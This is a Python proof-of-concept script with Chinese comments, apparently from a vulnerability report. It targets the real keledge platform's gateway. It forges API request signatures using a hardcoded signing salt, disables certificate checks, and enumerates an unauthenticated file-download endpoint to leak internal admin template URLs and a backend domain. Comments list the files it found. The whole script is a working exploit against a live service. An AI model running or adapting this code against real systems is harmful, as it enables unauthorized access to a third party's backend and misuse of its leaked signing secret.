#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
可知平台（keledge）Gateway /v1/api/file/download 未授权枚举后台模板下载地址
=============================================================================
- 入口: https://gateway.keledge.com/transfer/v1/api/file/download?fileName=<1..19>&<签名参数>&Token=<sha1>
- 签名: 复用「签名可伪造」条目，AppId=7
- 前置: 无需任何账号/登录态
- 判据: 200 {"Success":true,"Code":200,"Description":"成功","Data":"https://apiphp.keledge.com/downloads/<模板文件名>"}
"""
import hashlib, uuid, time, urllib.parse, urllib.request, ssl, json

SALT = 'OI2W_YeeUw%OHutldsad1xae1'
BASE = 'https://gateway.keledge.com/transfer'
APP_ID = '7'

def forge(params):
    concat = ''.join(f'{k}={params[k]}' for k in sorted(params.keys(), key=lambda k: k.lower()))
    return hashlib.sha1((concat + SALT).encode('utf-8')).hexdigest()

def call(api, extra=None):
    p = {
        'AccessToken': '', 'DeviceToken': '',
        'ApiName': api, 'BridgePlatformName': 'kezhi_web',
        'random': '0.00349', 'nonce': str(uuid.uuid4()),
        'AppId': APP_ID,
        'timestamp': time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime()),
        'apiversion': '1.0', 'appversion': '1.9.0',
    }
    if extra:
        p.update(extra)
    p['Token'] = forge(p)
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    url = BASE + api + '?' + urllib.parse.urlencode(p)
    req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
    r = urllib.request.urlopen(req, timeout=30, context=ctx)
    return r.status, r.read().decode('utf-8', 'replace')

if __name__ == '__main__':
    for i in range(1, 20):
        s, b = call('/v1/api/file/download', {'fileName': str(i)})
        try:
            d = json.loads(b)['Data']
            print(f'[{s}] fileName={i} -> {d}')
        except Exception:
            print(f'[{s}] fileName={i} -> {b[:120]}')
    # 实测映射:
    #   1  -> topic-import-demo.xlsx
    #   4  -> redeem-code-generate1.xlsx
    #   10 -> import-user.xlsx
    #   12 -> order_book.xlsx
    # 泄露点: Data 暴露内部 PHP 后端域名 apiphp.keledge.com 及后台功能面
    #   (用户导入、兑换码生成、订单管理)。